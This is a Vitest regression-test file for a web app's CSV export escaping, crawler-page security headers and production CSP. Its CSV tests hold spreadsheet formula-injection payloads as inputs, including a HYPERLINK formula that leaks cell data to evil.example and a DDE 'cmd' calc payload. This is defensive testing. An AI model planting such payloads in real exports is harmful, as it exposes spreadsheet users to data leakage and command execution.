import { describe, expect, it } from 'vitest';
import { readFileSync } from 'node:fs';
import { resolve } from 'node:path';

import { neutralizeSpreadsheetFormula, toCsv, toCsvCell } from '@/utils/csv';
import { BOT_HTML_SECURITY_HEADERS } from '../../../functions/seo-shared';

/**
 * Cycle H (traditional cybersecurity) web regressions.
 * - CYCLE-H-H15-01: CSV exports never hand a spreadsheet a formula.
 * - CYCLE-H-H14-01: crawler HTML from the Pages middleware is script-free.
 * - CYCLE-H-H14-02: the production CSP names no loopback API.
 */
describe('CYCLE-H-H15-01 CSV formula neutralisation', () => {
  it.each([
    '=HYPERLINK("https://evil.example/?"&A2,"Open")',
    '+1+cmd|\' /C calc\'!A0',
    '-2+3',
    '@SUM(A1:A9)',
    '\t=1+1',
    '\r=1+1',
  ])('prefixes %s with an apostrophe', (value) => {
    expect(neutralizeSpreadsheetFormula(value)).toBe(`'${value}`);
  });

  it('keeps ordinary text, plain numbers and emoji as they are', () => {
    for (const value of ['Ada Obi', '12500.00', '-12.50', 'Àdìrẹ́ 👗', 'a=b', '']) {
      expect(neutralizeSpreadsheetFormula(value)).toBe(value);
    }
  });

  it('quotes every cell and doubles embedded quotes', () => {
    expect(toCsvCell('say "hi"')).toBe('"say ""hi"""');
    expect(toCsvCell(null)).toBe('""');
    expect(toCsvCell('=1+1')).toBe(`"'=1+1"`);
  });

  it('builds rows: a hostile customer name stays text, totals stay numbers', () => {
    const csv = toCsv([
      ['order_id', 'customer_name', 'total_amount'],
      ['o-1', '=HYPERLINK("https://evil.example")', '15000.00'],
    ]);
    expect(csv).toBe(
      '"order_id","customer_name","total_amount"\n' +
        `"o-1","'=HYPERLINK(""https://evil.example"")","15000.00"`,
    );
  });

  it('the brand order export uses the safe builder', () => {
    const source = readFileSync(
      resolve(__dirname, '../../pages/dashboard/OrderManagement.tsx'),
      'utf8',
    );
    expect(source).toMatch(/import \{ toCsv \} from '@\/utils\/csv'/);
    expect(source).not.toMatch(/row\.map\(\(cell\) => `"/);
  });
});

describe('CYCLE-H-H14-01 crawler HTML headers', () => {
  it('forbids scripts, framing and MIME sniffing', () => {
    const csp = BOT_HTML_SECURITY_HEADERS['Content-Security-Policy'];
    expect(csp).toContain("default-src 'none'");
    expect(csp).toContain("frame-ancestors 'none'");
    expect(csp).not.toMatch(/script-src/);
    expect(BOT_HTML_SECURITY_HEADERS['X-Content-Type-Options']).toBe('nosniff');
    expect(BOT_HTML_SECURITY_HEADERS['X-Frame-Options']).toBe('DENY');
  });

  it('the middleware applies them to the bot response', () => {
    const source = readFileSync(
      resolve(__dirname, '../../../functions/_middleware.ts'),
      'utf8',
    );
    expect(source).toContain('...BOT_HTML_SECURITY_HEADERS');
  });
});

describe('CYCLE-H-H14-02 production CSP', () => {
  it.each(['public/_headers', 'vercel.json', 'scripts/generate-security-headers.cjs'])(
    '%s lists no loopback API host',
    (file) => {
      const text = readFileSync(resolve(__dirname, '../../..', file), 'utf8');
      expect(text).not.toMatch(/(?:https?|wss?):\/\/(?:localhost|127\.0\.0\.1):3040/);
    },
  );
});
